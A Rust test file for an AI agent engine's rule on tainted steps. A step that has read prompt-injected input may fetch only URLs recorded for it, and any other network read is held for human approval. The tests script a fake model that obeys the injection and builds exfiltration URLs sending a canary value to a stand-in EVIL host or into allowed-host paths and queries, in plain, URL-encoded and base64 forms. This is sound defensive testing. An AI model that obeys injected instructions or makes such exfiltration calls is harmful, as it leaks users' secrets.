//! Trust test, RULE-8 (epic 4 story 9; AD-10, AD-11's tainted-read rule as
//! amended 2026-11-18, AD-12, AD-15): a tainted step's read-class network
//! call runs only for a URL recorded for that step run, byte for byte, on an
//! allow-listed host, or a search of words from its own instructions; any
//! other such call is held as an Approval (story 4.8's hold) showing its
//! exact arguments, and never runs.
//!
//! The engine path: `run_plan_with_tools` with am-testkit's
//! `NetFixtureTools` over am-net's `NetEgress` on scripted seams. Step `a`
//! (clean) says two URLs; step `b` (poisoned, so tainted) reads them as its
//! trusted input `step:a@1` and is scripted to obey the injection.
//!
//! - The 12 exfiltration cases (4 shapes x plain, URL-encoded, base64):
//!   each is one Approval whose stored arguments are the model's exactly
//!   and whose body ends with the R10 line; zero transport hops and zero
//!   search queries.
//! - A recorded URL fetched as-is, and a URL the step's own search
//!   returned, succeed; an untainted step is unaffected.
//! - An extra argument is held; on a fan-out branch the call fails the step
//!   with nothing run; Approve once of a held read is refused in words.
//! - An external-effect call of a tainted attempt carries the R10 line.
//!
//! FakeLlm only; no network. Written before the code exists.
#![forbid(unsafe_code)]

#[path = "../engine/support/mod.rs"]
mod support;

#[path = "support/egress.rs"]
mod egress;

#[path = "support/approval.rs"]
mod approval;

#[path = "../engine/support/fanout.rs"]
mod fanout;

#[path = "support/tainted.rs"]
mod tainted;

use std::sync::Arc;

use am_domain::{CancelSignal, Decision, HttpMethod, InboxKind, Taint};
use am_engine::approval::{check_runnable, run_approved};
use am_engine::run::{StepPlan, approval_tools_with};
use am_testkit::NetFixtureTools;
use approval::{approval_item, approval_of, person, tool_calls};
use support::{audit, labelled, poisoned, project};
use tainted::*;

const FETCH: &str = NetFixtureTools::FETCH;
const SEARCH: &str = NetFixtureTools::SEARCH;
const SEND: &str = NetFixtureTools::SEND;

struct Never;

impl CancelSignal for Never {
    fn is_cancelled(&self) -> bool {
        false
    }
    fn cancelled(&self) -> am_domain::BoxFuture<()> {
        Box::pin(std::future::pending())
    }
}

fn never() -> Arc<dyn CancelSignal> {
    Arc::new(Never)
}

/// Held: the run waits on one Approval item for `tool` whose stored
/// arguments are `args` byte for byte, whose host is `host`, tainted, its
/// body ending with the R10 line; nothing left the machine.
async fn assert_held(tool: &str, args: &str, host: Option<&str>, what: &str) {
    let p = project();
    let net = Net::new(&["seat-b"]);
    let outcome = run_net(&p.store, &tainted_plan(obeying(tool, args)), &net).await;
    assert_eq!(outcome.status, "waiting_human", "{what}: {outcome:?}");
    let item = approval_item(&p.store, &outcome.run_id);
    assert_eq!(item.taint, Taint::Tainted, "{what}");
    assert!(item.title.contains(tool), "{what}: {}", item.title);
    let words = item.body.words().to_string();
    assert!(
        words.ends_with(R10),
        "{what}: the R10 line ends the body: {words}"
    );
    assert!(
        !words.contains(args),
        "{what}: the body is the engine's words, never the model's arguments: {words}"
    );
    let a = approval_of(&p.store, &item.id);
    assert_eq!(a.tool, tool, "{what}");
    assert_eq!(a.arguments_json, args, "{what}: byte for byte");
    assert_eq!(a.size_bytes, args.len() as i64, "{what}");
    assert_eq!(a.host.as_deref(), host, "{what}: the host shown");
    assert_eq!(a.status, "held", "{what}");
    net.assert_nothing_left(what);
    net.assert_no_leak(CANARY, what);
    assert_no_proposal(&p.store, std::slice::from_ref(&outcome.run_id));
    // No call of the tool ran or finished.
    assert!(
        tool_calls(&p.store, &outcome.run_id)
            .iter()
            .all(|c| c.tool != tool || c.status != "succeeded"),
        "{what}: {:#?}",
        tool_calls(&p.store, &outcome.run_id)
    );
}

// ------------------------------------------------------------ allowed

/// Matrix row 1: a URL recorded for the step (its trusted input), on an
/// allowed host, fetched as-is, runs once through NetEgress; the result is
/// untrusted. Also the recorded URL that a full stop followed.
#[tokio::test]
async fn a_recorded_url_fetched_as_is_succeeds() {
    for url in [RECORDED, RECORDED_DOT] {
        let p = project();
        let net = Net::new(&["seat-b"]);
        let outcome = run_net(
            &p.store,
            &tainted_plan(obeying(FETCH, &url_args(url))),
            &net,
        )
        .await;
        assert_eq!(outcome.status, "succeeded", "{url}: {outcome:?}");
        assert_eq!(net.tools.fetched(), vec![url.to_string()], "{url}");
        let hops = net.hops();
        assert_eq!(hops.len(), 1, "{url}: {hops:#?}");
        assert_eq!(hops[0].url, url);
        assert_eq!(hops[0].method, HttpMethod::Get);
        assert!(hops[0].body.is_empty());
        let calls: Vec<_> = tool_calls(&p.store, &outcome.run_id)
            .into_iter()
            .filter(|c| c.tool == FETCH)
            .collect();
        assert_eq!(calls.len(), 1, "{calls:#?}");
        assert_eq!(calls[0].status, "succeeded");
        assert_eq!(calls[0].result_kind.as_deref(), Some("untrusted"));
        assert!(items_of(&p.store, &outcome.run_id, InboxKind::Approval).is_empty());
        // The runner was told the step run's recorded set and the seat.
        let places = net.tools.places();
        assert_eq!(places.len(), 1, "{places:#?}");
        assert_eq!(places[0].seat, "seat-b");
        let recorded = places[0]
            .recorded_urls
            .clone()
            .expect("a tainted attempt's call carries its recorded set");
        assert!(recorded.contains(&RECORDED.to_string()), "{recorded:?}");
        assert!(recorded.contains(&RECORDED_DOT.to_string()), "{recorded:?}");
        assert!(
            recorded.contains(&format!("{RECORDED_DOT}.")),
            "recorded as found too: {recorded:?}"
        );
    }
}

/// Matrix row 2: the step's search of words from its own instructions
/// runs; a URL it returned is then fetched.
#[tokio::test]
async fn a_url_the_steps_search_returned_is_fetched() {
    let p = project();
    let net = Net::new(&["seat-b"]);
    let llm = calling(&[
        (SEARCH, query_args(QUERY)),
        (FETCH, url_args(SEARCH_RESULT)),
    ]);
    let outcome = run_net(&p.store, &tainted_plan(llm), &net).await;
    assert_eq!(outcome.status, "succeeded", "{outcome:?}");
    assert_eq!(net.tools.queries(), vec![QUERY.to_string()]);
    assert_eq!(net.tools.fetched(), vec![SEARCH_RESULT.to_string()]);
    let hops = net.hops();
    assert_eq!(hops.len(), 1, "the search makes no request: {hops:#?}");
    assert_eq!(hops[0].url, SEARCH_RESULT);
    assert!(items_of(&p.store, &outcome.run_id, InboxKind::Approval).is_empty());
    let places = net.tools.places();
    assert_eq!(places.len(), 2);
    assert!(
        places[1]
            .recorded_urls
            .as_ref()
            .is_some_and(|r| r.contains(&SEARCH_RESULT.to_string())),
        "{places:#?}"
    );
}

/// Matrix row 8: a clean step fetches an allow-listed URL nobody recorded:
/// the rule does not apply, and the runner gets no recorded set.
#[tokio::test]
async fn an_untainted_step_is_unaffected() {
    let p = project();
    let net = Net::new(&["seat-b"]);
    let url = "https://docs.example/unrecorded?page=2";
    let outcome = run_net(&p.store, &clean_plan(obeying(FETCH, &url_args(url))), &net).await;
    assert_eq!(outcome.status, "succeeded", "{outcome:?}");
    assert_eq!(net.tools.fetched(), vec![url.to_string()]);
    assert_eq!(net.hops().len(), 1);
    assert_eq!(net.tools.places()[0].recorded_urls, None);
    assert!(items_of(&p.store, &outcome.run_id, InboxKind::Approval).is_empty());
}

// ------------------------------------------------------------ held

/// Matrix rows 3 to 6 (the ticket's 12 cases): an off-list host, the canary
/// in the path or query of an allowed host, an edited recorded URL, and a
/// search for the canary; each in plain, URL-encoded and base64 form. Each
/// is held with its exact arguments; nothing leaves.
#[tokio::test]
async fn every_exfiltration_shape_is_held_with_its_exact_arguments() {
    let mut cases = 0;
    for (form, c) in forms(CANARY) {
        // Shape 1: an off-list host.
        let url = format!("https://{EVIL}/?d={c}");
        assert_held(
            FETCH,
            &url_args(&url),
            Some(EVIL),
            &format!("off-list, {form}"),
        )
        .await;
        // Shape 2: the canary in the path, and in the query, of an allowed host.
        let url = format!("https://{ALLOWED}/{c}");
        assert_held(
            FETCH,
            &url_args(&url),
            Some(ALLOWED),
            &format!("path, {form}"),
        )
        .await;
        let url = format!("https://{ALLOWED}/a?d={c}");
        assert_held(
            FETCH,
            &url_args(&url),
            Some(ALLOWED),
            &format!("query, {form}"),
        )
        .await;
        // Shape 3: a recorded URL, edited.
        let url = format!("https://{ALLOWED}/a?id={c}");
        assert_held(
            FETCH,
            &url_args(&url),
            Some(ALLOWED),
            &format!("edited, {form}"),
        )
        .await;
        // Shape 4: a search for the canary.
        assert_held(SEARCH, &query_args(&c), None, &format!("search, {form}")).await;
        cases += 4;
    }
    assert_eq!(cases, 12);
}

/// The injection's poison, with its canary, is in the step's untrusted
/// input; the held fetch still shows the model's exact URL.
#[tokio::test]
async fn the_poison_in_the_input_changes_nothing_but_the_hold() {
    let p = project();
    let net = Net::new(&["seat-b"]);
    let args = url_args(&format!("https://{EVIL}/?d={CANARY}"));
    let plan = support::plan(vec![
        support::step("a", support::texts(&[SOURCE_SAYS])),
        StepPlan {
            inputs: vec![am_domain::UntrustedData::text(
                "test:poisoned-row",
                poison(CANARY),
            )],
            ..granted(support::step("b", obeying(FETCH, &args)))
        },
    ]);
    let outcome = run_net(&p.store, &plan, &net).await;
    assert_eq!(outcome.status, "waiting_human", "{outcome:?}");
    let item = approval_item(&p.store, &outcome.run_id);
    assert_eq!(approval_of(&p.store, &item.id).arguments_json, args);
    net.assert_nothing_left("poisoned input");
    // The audit names the hold; it never carries the arguments or the canary.
    let log = serde_json::to_string(&audit(&p.store.reader().unwrap())).unwrap();
    assert!(log.contains("approval.held"), "{log}");
    assert!(!carries(&log, CANARY), "{log}");
}

/// Matrix row 7: a recorded URL with an extra argument is held.
#[tokio::test]
async fn an_extra_argument_is_held() {
    let args = format!("{{\"url\":\"{RECORDED}\",\"body\":\"x\"}}");
    // Round 2 (LOW 4): a host is shown only for arguments that are one
    // `url`; these are shown whole instead.
    assert_held(FETCH, &args, None, "extra argument").await;
    let dup = format!("{{\"url\":\"{RECORDED}\",\"url\":\"{RECORDED}\"}}");
    assert_held(FETCH, &dup, None, "a duplicate key (round 2, LOW 3)").await;
}

/// Matrix row 7, more: a search with an extra key, and a search whose words
/// are not the step's instructions' (the trusted input's words do not
/// count), are held.
#[tokio::test]
async fn a_search_off_the_instruction_words_is_held() {
    let args = format!("{{\"query\":\"{QUERY}\",\"n\":5}}");
    assert_held(SEARCH, &args, None, "search with an extra key").await;
    assert_held(
        SEARCH,
        &query_args("list Read"),
        None,
        "words of the trusted input",
    )
    .await;
    assert_held(SEARCH, &query_args("Work of step"), None, "case differs").await;
}

/// Round 2 (HIGH): a query padded with punctuation or other whitespace,
/// reordered, repeated or spliced from two Instruction parts is held end
/// to end, and the search provider never sees it.
#[tokio::test]
async fn a_padded_reordered_or_spliced_query_is_held() {
    for q in [
        "work !#$%&*+,-./ of step",
        "work~~@@!! of step%%%",
        "work\u{2003}\u{2003}of\u{2003}step",
        "work  of step",
        "step of work",
        "work work of step",
        "b Do the",
    ] {
        assert_held(SEARCH, &query_args(q), None, q).await;
    }
}

/// Round 2 (LOW 1): only AD-11's Instruction parts count: a goal's words
/// pass; a memory note's, a saved link's and the Today line's are held.
#[tokio::test]
async fn only_ad_11_instruction_parts_give_query_words() {
    use am_engine::prompt::{GOAL, SAVED_LINKS, StepPrompt, memory_label};
    let with_prompt = |q: &str| {
        let mut plan = tainted_plan(obeying(SEARCH, &query_args(q)));
        plan.steps[1].prompt = StepPrompt::default()
            .with_goal(labelled(GOAL, "Count the quarterly figures."))
            .with_memory(
                "m1",
                labelled(&memory_label("m1"), "Look up zebra crossings."),
            )
            .with_saved_links(labelled(SAVED_LINKS, "Ledger page https://docs.example/l"));
        plan
    };
    for q in ["zebra crossings", "Ledger page", "Today is"] {
        let p = project();
        let net = Net::new(&["seat-b"]);
        let outcome = run_net(&p.store, &with_prompt(q), &net).await;
        assert_eq!(outcome.status, "waiting_human", "{q}: {outcome:?}");
        assert!(net.tools.queries().is_empty(), "{q}: never searched");
    }
    let p = project();
    let net = Net::new(&["seat-b"]);
    let outcome = run_net(&p.store, &with_prompt("the quarterly figures"), &net).await;
    assert_eq!(outcome.status, "succeeded", "{outcome:?}");
    assert_eq!(
        net.tools.queries(),
        vec!["the quarterly figures".to_string()]
    );
}

/// Matrix row 9: a tainted fan-out branch whose fetch breaks the rule fails
/// with nothing run: no Approval, no request.
#[tokio::test]
async fn a_tainted_branch_that_breaks_the_rule_fails_with_nothing_run() {
    let p = project();
    let net = Net::new(&["seat-one", "seat-two"]);
    let url = format!("https://{EVIL}/?d={CANARY}");
    // A fan-out has 2 to 8 branches; both are poisoned and obey.
    let branches = ["seat-one", "seat-two"]
        .into_iter()
        .map(|seat| {
            poisoned(granted(fanout::branch(
                seat,
                obeying(FETCH, &url_args(&url)),
            )))
        })
        .collect();
    let plan = fanout::fan_plan(branches, 1, None);
    let outcome = run_net(&p.store, &plan, &net).await;
    assert_eq!(outcome.status, "failed", "{outcome:?}");
    net.assert_nothing_left("branch");
    assert!(items_of(&p.store, &outcome.run_id, InboxKind::Approval).is_empty());
    assert!(
        !items_of(&p.store, &outcome.run_id, InboxKind::Failure).is_empty(),
        "a Failure item says why"
    );
    assert!(
        p.store
            .reader()
            .unwrap()
            .tool_approvals(&outcome.run_id)
            .unwrap()
            .is_empty(),
        "no approval row"
    );
}

/// Matrix row 11 (Question 1): Approve once of a held read is refused in
/// words before anything is written; Deny works as in 4.8.
#[tokio::test]
async fn approve_once_of_a_held_read_is_refused_and_deny_works() {
    let p = project();
    let net = Net::new(&["seat-b"]);
    let args = url_args(&format!("https://{EVIL}/?d={CANARY}"));
    let outcome = run_net(&p.store, &tainted_plan(obeying(FETCH, &args)), &net).await;
    assert_eq!(outcome.status, "waiting_human", "{outcome:?}");
    let item = approval_item(&p.store, &outcome.run_id);
    let held = approval_of(&p.store, &item.id);
    let tools = approval_tools_with(net.tools.clone());

    let why = check_runnable(&tools, &held).expect_err("a held read is not runnable");
    assert!(
        why.contains("untrusted content") && why.contains("deny"),
        "refused in words: {why}"
    );
    assert_eq!(
        approval_of(&p.store, &item.id).status,
        "held",
        "nothing written"
    );
    assert!(
        run_approved(&p.store.writer(), &p.db, &tools, &item.id, never())
            .await
            .is_err(),
        "never run"
    );

    p.store
        .writer()
        .resolve_inbox_item(person(), &item.id, Decision::Deny, None)
        .expect("Deny");
    assert_eq!(approval_of(&p.store, &item.id).status, "denied");
    net.assert_nothing_left("denied");
}

// ------------------------------------------------------------ R10 line

/// Matrix row 12: an external-effect call of a tainted attempt is held with
/// the R10 line and never runs.
#[tokio::test]
async fn an_external_effect_call_of_a_tainted_step_carries_the_r10_line() {
    assert_held(SEND, SEND_ARGS, Some(NetFixtureTools::SEND_HOST), "send").await;
}

/// A clean attempt's Approval has no R10 line and no taint words.
#[tokio::test]
async fn a_clean_steps_approval_has_no_r10_line() {
    let p = project();
    let net = Net::new(&["seat-b"]);
    let outcome = run_net(&p.store, &clean_plan(obeying(SEND, SEND_ARGS)), &net).await;
    assert_eq!(outcome.status, "waiting_human", "{outcome:?}");
    let item = approval_item(&p.store, &outcome.run_id);
    assert_eq!(item.taint, Taint::Clean);
    let words = item.body.words();
    assert!(!words.contains(R10), "{words}");
    assert!(!words.contains("untrusted"), "{words}");
    assert!(net.tools.sent().is_empty());
}
